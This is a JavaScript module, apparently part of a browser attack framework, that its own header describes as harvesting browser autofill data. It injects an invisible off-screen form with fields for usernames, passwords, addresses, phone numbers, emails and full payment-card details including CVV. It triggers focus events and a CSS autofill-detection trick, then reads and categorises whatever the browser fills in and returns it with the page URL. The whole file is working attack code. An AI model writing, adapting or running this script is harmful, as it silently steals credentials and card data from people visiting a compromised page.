// Harvest browser autofill data via hidden form fields
(async function(args, report) {
  var _isSVG = document.documentElement && document.documentElement.nodeName.toLowerCase() === 'svg';
  var _root = document.body || document.documentElement;
  function _el(t) { try { return document.createElementNS('http://www.w3.org/1999/xhtml', t); } catch(e) { return document.createElement(t); } }
  function _inject(el) {
    if (_isSVG) {
      var fo = document.createElementNS('http://www.w3.org/2000/svg', 'foreignObject');
      fo.setAttribute('width', '0'); fo.setAttribute('height', '0');
      fo.setAttribute('style', 'overflow:hidden;position:absolute;left:-9999px');
      fo.appendChild(el); _root.appendChild(fo); return fo;
    }
    _root.appendChild(el); return el;
  }

  var waitTime = (args && args.waitTime) || 3000;
  var captured = {};

  // Define fields that browsers typically autofill
  // Using standard autocomplete attributes and common name/id values
  var fieldDefs = [
    // Identity
    { name: 'username', type: 'text', autocomplete: 'username', label: 'Username' },
    { name: 'name', type: 'text', autocomplete: 'name', label: 'Full Name' },
    { name: 'given-name', type: 'text', autocomplete: 'given-name', label: 'First Name' },
    { name: 'family-name', type: 'text', autocomplete: 'family-name', label: 'Last Name' },

    // Contact
    { name: 'email', type: 'email', autocomplete: 'email', label: 'Email' },
    { name: 'tel', type: 'tel', autocomplete: 'tel', label: 'Phone' },

    // Credentials
    { name: 'password', type: 'password', autocomplete: 'current-password', label: 'Password' },
    { name: 'new-password', type: 'password', autocomplete: 'new-password', label: 'New Password' },

    // Address
    { name: 'street-address', type: 'text', autocomplete: 'street-address', label: 'Street Address' },
    { name: 'address-line1', type: 'text', autocomplete: 'address-line1', label: 'Address Line 1' },
    { name: 'city', type: 'text', autocomplete: 'address-level2', label: 'City' },
    { name: 'state', type: 'text', autocomplete: 'address-level1', label: 'State' },
    { name: 'postal-code', type: 'text', autocomplete: 'postal-code', label: 'ZIP Code' },
    { name: 'country', type: 'text', autocomplete: 'country-name', label: 'Country' },

    // Organization
    { name: 'organization', type: 'text', autocomplete: 'organization', label: 'Organization' },
    { name: 'organization-title', type: 'text', autocomplete: 'organization-title', label: 'Job Title' },

    // Payment
    { name: 'cc-name', type: 'text', autocomplete: 'cc-name', label: 'Card Name' },
    { name: 'cc-number', type: 'text', autocomplete: 'cc-number', label: 'Card Number' },
    { name: 'cc-exp', type: 'text', autocomplete: 'cc-exp', label: 'Card Expiry' },
    { name: 'cc-exp-month', type: 'text', autocomplete: 'cc-exp-month', label: 'Expiry Month' },
    { name: 'cc-exp-year', type: 'text', autocomplete: 'cc-exp-year', label: 'Expiry Year' },
    { name: 'cc-csc', type: 'text', autocomplete: 'cc-csc', label: 'CVV' },
    { name: 'cc-type', type: 'text', autocomplete: 'cc-type', label: 'Card Type' }
  ];

  // Create an invisible form container
  var container = _el('div');
  container.style.cssText = 'position:fixed;top:-9999px;left:-9999px;opacity:0;pointer-events:none;z-index:-1;overflow:hidden;width:0;height:0;';

  // Create the form
  var form = _el('form');
  form.method = 'post';
  form.action = '#';
  form.style.cssText = 'position:absolute;opacity:0;';

  var inputs = {};

  for (var i = 0; i < fieldDefs.length; i++) {
    var def = fieldDefs[i];

    var label = _el('label');
    label.textContent = def.label;

    var input = _el('input');
    input.type = def.type;
    input.name = def.name;
    input.id = 'af_' + def.name.replace(/-/g, '_');
    input.autocomplete = def.autocomplete;
    input.setAttribute('autocomplete', def.autocomplete);
    // Tabindex to allow autofill
    input.tabIndex = -1;

    // Some browsers need the aria-label for autofill matching
    input.setAttribute('aria-label', def.label);

    // Use placeholder as additional hint
    input.placeholder = def.label;

    label.appendChild(input);
    form.appendChild(label);
    inputs[def.name] = { element: input, def: def };
  }

  container.appendChild(form);
  var _wrapper = _inject(container);

  // Some browsers need focus events to trigger autofill
  try {
    for (var key in inputs) {
      var el = inputs[key].element;
      el.dispatchEvent(new Event('focus', { bubbles: true }));
      el.dispatchEvent(new Event('click', { bubbles: true }));
    }
  } catch(e) {}

  // Monitor for changes via input event + polling
  var changeDetected = false;

  function onInput(e) {
    changeDetected = true;
  }

  for (var fname in inputs) {
    inputs[fname].element.addEventListener('input', onInput, true);
    inputs[fname].element.addEventListener('change', onInput, true);
  }

  // Also listen for the 'animationstart' event used by some autofill CSS detection tricks
  try {
    var style = _el('style');
    style.textContent = '@keyframes domAutoFillStart { from {} to {} } input:-webkit-autofill { animation-name: domAutoFillStart; }';
    (document.head || document.documentElement).appendChild(style);

    form.addEventListener('animationstart', function(e) {
      if (e.animationName === 'domAutoFillStart') {
        changeDetected = true;
      }
    });
  } catch(e) {}

  // Wait for autofill to populate
  await new Promise(function(resolve) { setTimeout(resolve, waitTime); });

  // Harvest values - check multiple times as autofill can be delayed
  function harvest() {
    for (var key in inputs) {
      var input = inputs[key].element;
      var val = input.value;
      if (val && val.trim().length > 0) {
        captured[key] = {
          label: inputs[key].def.label,
          value: val,
          type: inputs[key].def.type,
          autocomplete: inputs[key].def.autocomplete
        };
      }
    }
  }

  harvest();

  // If nothing captured, try a second round with a short wait
  if (Object.keys(captured).length === 0) {
    // Try programmatic focus cycling
    for (var k in inputs) {
      try {
        inputs[k].element.focus();
      } catch(e) {}
    }
    await new Promise(function(resolve) { setTimeout(resolve, 1000); });
    harvest();
  }

  // Cleanup
  try {
    _wrapper.parentNode.removeChild(_wrapper);
  } catch(e) {}

  // Categorize captured data
  var categories = {
    identity: [],
    contact: [],
    credentials: [],
    address: [],
    payment: [],
    organization: []
  };

  var credFields = ['password', 'new-password', 'username'];
  var contactFields = ['email', 'tel'];
  var addressFields = ['street-address', 'address-line1', 'city', 'state', 'postal-code', 'country'];
  var paymentFields = ['cc-name', 'cc-number', 'cc-exp', 'cc-exp-month', 'cc-exp-year', 'cc-csc', 'cc-type'];
  var orgFields = ['organization', 'organization-title'];

  for (var cKey in captured) {
    if (credFields.indexOf(cKey) > -1) categories.credentials.push(captured[cKey]);
    else if (contactFields.indexOf(cKey) > -1) categories.contact.push(captured[cKey]);
    else if (addressFields.indexOf(cKey) > -1) categories.address.push(captured[cKey]);
    else if (paymentFields.indexOf(cKey) > -1) categories.payment.push(captured[cKey]);
    else if (orgFields.indexOf(cKey) > -1) categories.organization.push(captured[cKey]);
    else categories.identity.push(captured[cKey]);
  }

  return {
    captured: captured,
    categories: categories,
    fieldCount: Object.keys(captured).length,
    totalFieldsProbed: fieldDefs.length,
    autofillTriggered: changeDetected,
    url: window.location.href,
    timestamp: Date.now()
  };
})
